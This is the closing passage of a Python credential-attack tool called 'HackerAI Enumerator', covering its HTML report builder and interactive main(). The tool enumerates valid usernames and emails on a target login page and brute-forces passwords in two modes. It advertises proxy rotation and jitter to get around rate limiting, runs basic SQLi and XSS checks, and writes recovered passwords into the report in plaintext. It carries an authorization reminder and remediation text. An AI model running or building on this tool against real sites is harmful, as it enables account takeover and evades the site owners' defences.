        """Generate an HTML report containing the scan summary, findings, logs and remediation tips."""
        try:
            timestamp = datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')
            report_file = os.path.join(self.config.report_dir, f'HM_report_{timestamp}.html')

            duration = None
            if self.scan_start_time and self.scan_end_time:
                duration = round(self.scan_end_time - self.scan_start_time, 2)

            remediation_map = {
                'SQLi': (
                    "Use parameterized queries / prepared statements for all database access. "
                    "Avoid concatenating user input into SQL strings. Validate and sanitize inputs, apply least-privilege to DB accounts, "
                    "and enable web application firewall (WAF) rules for SQL injection patterns. "
                    "Test fixes using positive/negative test cases and payloads similar to those used in this scan."
                ),
                'XSS': (
                    "Escape or encode all untrusted output before rendering in HTML. Use contextual output encoding "
                    "(HTML entity encoding, attribute encoding, JS encoding) and set appropriate Content-Security-Policy (CSP) headers. "
                    "Validate input lengths and allowed characters server-side, and prefer using frameworks' templating output-encoding features."
                ),
                'Username_Enumeration': (
                    "Normalize responses for authentication-related requests so they do not reveal whether a username exists. "
                    "Return the same generic error message (e.g., 'Invalid username or password') and status code for both existing and non-existing accounts. "
                    "Implement consistent timing and rate-limiting to avoid timing-based enumeration."
                ),
                'Email_Enumeration': (
                    "Avoid revealing account existence in responses (signup, password reset, login). "
                    "Return uniform messages and HTTP status codes for flows that check an email's existence. "
                    "Use multi-step verification (send generic 'if this email exists, we've sent an email') and rate-limit attempts."
                )
            }

            html = [
                '<!doctype html>',
                '<html lang="en">',
                '<head>',
                '  <meta charset="utf-8">',
                f'  <title>HM Enumerator Report - {escape(self.target_url)}</title>',
                '  <style>',
                '    body { font-family: Arial, sans-serif; padding: 20px; }',
                '    h1 { color: #b30000 }',
                '    table { border-collapse: collapse; width: 100%; margin-bottom: 20px }',
                '    th, td { border: 1px solid #ddd; padding: 8px; }',
                '    th { background: #f4f4f4; }',
                '    .ok { color: green }',
                '    .vuln { color: red }',
                '    .mono { font-family: monospace; background:#f9f9f9; padding:2px 4px; border-radius:3px }',
                '    .remediation { background:#fff8e6; padding:10px; border-left:4px solid #f0c14b; margin-bottom:12px }',
                '  </style>',
                '</head>',
                '<body>',
                f'  <h1>HM Enumerator Report</h1>',
                f'  <p><strong>Target:</strong> {escape(self.target_url)}</p>',
                f'  <p><strong>Generated:</strong> {timestamp} UTC</p>',
            ]

            if duration is not None:
                html.append(f'  <p><strong>Duration:</strong> {duration} seconds</p>')
            
            if self.baseline_fingerprint:
                html.append(f'  <p><strong>Enumeration Baseline (Invalid):</strong> HTTP {self.baseline_fingerprint[0]}, Length {self.baseline_fingerprint[1]} bytes.</p>')

            # Vulnerabilities
            html.append('  <h2>Vulnerability Scan Summary</h2>')
            html.append('  <table>')
            html.append('    <tr><th>Vulnerability</th><th>Status</th></tr>')
            for vuln, status in self.vulnerabilities.items():
                status_label = 'Vulnerable' if status else 'Not Vulnerable'
                cls = 'vuln' if status else 'ok'
                html.append(f'    <tr><td>{escape(vuln)}</td><td class="{cls}">{escape(status_label)}</td></tr>')
            html.append('  </table>')
            
            # Valid accounts (usernames + emails)
            valid_accounts = self.valid_usernames + self.valid_emails
            html.append('  <h2>Valid Accounts Found</h2>')
            if valid_accounts:
                html.append('  <table>')
                html.append('    <tr><th>Account ID (Username/Email)</th><th>Enumeration Reason</th></tr>')
                for item in valid_accounts:
                    html.append(f"    <tr><td>{escape(item['account_id'])}</td><td>{escape(item.get('message',''))}</td></tr>")
                html.append('  </table>')
            else:
                html.append('  <p>No valid accounts found.</p>')

            # Credentials
            html.append('  <h2>Credentials Discovered</h2>')
            if self.credentials_found:
                html.append('  <table>')
                html.append('    <tr><th>Account ID</th><th>Password</th></tr>')
                for c in self.credentials_found:
                    html.append(f"    <tr><td>{escape(c['account_id'])}</td><td>{escape(c['password'])}</td></tr>")
                html.append('  </table>')
            else:
                html.append('  <p>No credentials discovered.</p>')

            # Remediation / How to fix (for any vulnerabilities found)
            html.append('  <h2>Remediation & Fixes</h2>')
            any_vuln = any(self.vulnerabilities.values())
            if any_vuln:
                for vuln, status in self.vulnerabilities.items():
                    if status:
                        guidance = remediation_map.get(vuln, "No remediation guidance available.")
                        html.append(f'  <div class="remediation"><h3>{escape(vuln)}</h3><p>{escape(guidance)}</p></div>')
            else:
                html.append('  <p>No vulnerabilities detected — no remediation required.</p>')

            # Link to log
            log_files = []
            for handler in getattr(self.logger, 'handlers', []):
                if isinstance(handler, logging.FileHandler):
                    log_files.append(handler.baseFilename)
            if log_files:
                html.append('  <h2>Logs</h2>')
                for lf in log_files:
                    html.append(f'  <p>Log file: {escape(lf)}</p>')

            html.append('  <hr>')
            html.append('  <p>Report generated by <mark>HackerAI Enumerator v3.0 (Professional)</mark></p>')
            html.append('<H5><center>Tested By : Hisham Al-Hamdi</center></H5>')
            html.append('</body>')
            html.append('</html>')

            with open(report_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(html))

            self.logger.info(f'Report generated: {report_file}')
            self.print_status(f'Report saved to: {report_file}', 'success')

        except Exception as e:
            self.print_status(f"Failed to generate HTML report: {e}", 'error')


def main():
    if len(sys.argv) != 3:
        usage = f"""
{Colors.BOLD}--------------------------------------------------------------{Colors.ENDC}
{Colors.RED}{Colors.BOLD}Usage:{Colors.ENDC} {Colors.BOLD}python3 HMEN.py <account_list_file> <password_list_file>{Colors.ENDC}
{Colors.RED}{Colors.BOLD}Example:{Colors.ENDC} {Colors.BOLD}python3 HMEN.py accounts.txt passwords.txt{Colors.ENDC}
{Colors.BOLD}--------------------------------------------------------------{Colors.ENDC}
{Colors.YELLOW}{Colors.BOLD}HackerAI Enumerator v3.0 (Professional) - authorized security testing only{Colors.ENDC}
{Colors.RED}{Colors.BOLD}PRO Features:{Colors.ENDC}
  • Stealth: Configurable delay, Jitter, and Proxy rotation for anti-rate-limiting.
  • Robustness: Diff-Based Enumeration (detects subtle response differences after a baseline is set).
  • Performance: Single, large thread pool for all brute-force attempts.
  • Vulnerability scanning: basic SQL injection & XSS checks.
  • Modes: Scan & Enumerate (targeted) | Brute Force (all combos).
  • Outputs: colorized terminal output, rotating file logs, and a dynamic HTML report.
"""
        print(usage)
        sys.exit(1)

    # Arguments
    account_list_file = sys.argv[1]
    password_list_file = sys.argv[2]
    
    print(BANNER)
    print(f"{Colors.CYAN}[*]{Colors.PURPLE} HackerAI Enumerator v3.0 {Colors.ENDC} | {Colors.YELLOW}Professional Security Testing Tool{Colors.ENDC}\n")
    print(f"{Colors.CYAN}[*]{Colors.ENDC} Generated By: {Colors.BLUE}Hisham Al-Hamdi{Colors.ENDC} | {Colors.BLUE}2025{Colors.ENDC} \n")
    print(f"{Colors.YELLOW}Authorization reminder:{Colors.ENDC} Only run this tool against systems you own or have explicit permission to test.\n")

    target_url = input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter target URL (e.g., http://example.com/login.php): ").strip()
    if not target_url:
        print(f"{Colors.RED}[!]{Colors.ENDC} Error: Target URL cannot be empty")
        sys.exit(1)

    try:
        threads = int(input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter number of threads (recommended 10-30, default 10): ") or 10)
    except ValueError:
        threads = 10
        
    proxies_file = input(f"{Colors.YELLOW}[?]{Colors.ENDC} Path to proxy list file (e.g., proxies.txt, press Enter to skip): ").strip() or None
    proxy_list = []
    if proxies_file and os.path.exists(proxies_file):
        try:
            with open(proxies_file, 'r') as f:
                proxy_list = [line.strip() for line in f if line.strip()]
            print(f"{Colors.GREEN}[+]{Colors.ENDC} Loaded {len(proxy_list)} proxies.")
        except Exception as e:
            print(f"{Colors.RED}[!]{Colors.ENDC} Error reading proxy file: {e}")

    # Field Detection Prompts
    print(f"\n{Colors.YELLOW}[?]{Colors.ENDC} Form field auto-detection will run first, but you can override specific names now.")
    username_field_name = input(f"{Colors.YELLOW}Username/email field name (press Enter for auto-detect): {Colors.ENDC}").strip() or None
    password_field_name = input(f"{Colors.YELLOW}Password field name (press Enter for auto-detect): {Colors.ENDC}").strip() or None

    # Optionally allow custom log/report directories
    log_dir = input(f"{Colors.YELLOW}Log directory (default 'logs'): {Colors.ENDC}").strip() or 'logs'
    report_dir = input(f"{Colors.YELLOW}Report directory (default 'reports'): {Colors.ENDC}").strip() or 'reports'


    # Menu selection: Scan & Enumerate or Brute Force all combos
    print(f"\n{Colors.RED}{Colors.BOLD}[*]Choose an operation mode:{Colors.ENDC}")
    print(f"{Colors.BOLD}  1) Scan & Enumerate (vulnerability check, account enumeration, then brute-force ONLY valid accounts)")
    print(f"{Colors.BOLD}  2) Brute Force (attempt all account × password combinations)")
    choice = input(f"{Colors.YELLOW}Select 1 or 2 (default 1): {Colors.ENDC}").strip() or "1"
    if choice not in ('1', '2'):
        print(f"{Colors.RED}Invalid selection. Exiting.{Colors.ENDC}")
        sys.exit(1)

    email_file_for_mode1 = None
    username_file_for_mode1 = None

    if choice == '1':
        print(f"\n{Colors.YELLOW}[!]{Colors.ENDC} You provided one account list: {account_list_file}")
        
        print(f"\n{Colors.RED}{Colors.BOLD}[*]Account list split for enumeration (Mode 1):{Colors.ENDC}")
        print(f"{Colors.BOLD}  1) The file '{account_list_file}' contains emails (use one list to check both types).")
        print(f"{Colors.BOLD}  2) The file '{account_list_file}' contains usernames (use one list to check both types).")
        print(f"{Colors.BOLD}  3) Provide specific lists for Usernames and Emails (recommended for best results).")
        account_type_choice = input(f"{Colors.YELLOW}Select 1, 2, or 3 (default 3): {Colors.ENDC}").strip() or "3"

        if account_type_choice == '1':
            email_file_for_mode1 = account_list_file
        elif account_type_choice == '2':
            username_file_for_mode1 = account_list_file
        elif account_type_choice == '3':
             username_file_for_mode1 = input(f"{Colors.YELLOW}Enter the Username list file path (press Enter to use initial file as default/mixed): {Colors.ENDC}").strip() or account_list_file
             email_file_for_mode1 = input(f"{Colors.YELLOW}Enter the Email list file path (press Enter to use initial file as default/mixed): {Colors.ENDC}").strip() or account_list_file
        else:
            print(f"{Colors.RED}Invalid account type selection. Exiting.{Colors.ENDC}")
            sys.exit(1)

    # Initialize configuration
    config = HMConfig(
        target_url,
        max_threads=threads,
        username_field_name=username_field_name,
        password_field_name=password_field_name,
        log_dir=log_dir,
        report_dir=report_dir,
        proxy_list=proxy_list,
        initial_delay=0.3, # Start with a lower, more realistic delay
        jitter=0.7 # Max 0.7s jitter applied to the delay
    )

    enumerator = HMEnumerator(config)

    if choice == '1':
        # Mode 1: Scan, Enumerate, Brute-force Valid
        enumerator.enumerate_credentials(
            email_file=email_file_for_mode1, 
            password_file=password_list_file,
            username_file=username_file_for_mode1
        )
    else:
        # Mode 2: Brute-force all combos
        # Pass the single account list as both the email and username file for comprehensive testing
        enumerator.brute_force_all(
            password_file=password_list_file,
            email_file=account_list_file,
            username_file=account_list_file
        )


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nExiting Program...\n")
        exit()
